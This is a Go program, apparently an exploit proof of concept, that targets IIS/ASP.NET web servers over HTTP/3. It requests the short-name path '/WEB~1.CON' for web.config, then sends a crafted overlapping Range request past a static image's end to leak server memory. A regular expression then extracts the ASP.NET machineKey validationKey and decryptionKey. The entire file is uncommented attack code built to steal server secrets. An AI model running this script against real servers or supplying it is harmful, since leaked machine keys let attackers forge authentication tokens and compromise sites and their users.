package main

import (
	"fmt"
	"io"
	"net/http"
	"os"
	"regexp"

	"github.com/quic-go/http3"
)

func main() {
	client := &http.Client{Transport: &http3.RoundTripper{}}
	target := os.Args[1]
	vehicle := target + "/assets/logo.png"
	client.Get(vehicle)
	resp, _ := client.Get(vehicle)
	body, _ := io.ReadAll(resp.Body)
	size := len(body)
	client.Get(target + "/WEB~1.CON")
	client.Get(target + "/WEB~1.CON")
	req, _ := http.NewRequest("GET", vehicle, nil)
	req.Header.Set("Range", fmt.Sprintf("bytes=%d-,%d-", size, 2048))
	leakResp, _ := client.Do(req)
	leaked, _ := io.ReadAll(leakResp.Body)
	re := regexp.MustCompile(`validationKey="[^"]+".*decryptionKey="[^"]+"`)
	fmt.Println(re.FindString(string(leaked)))
}
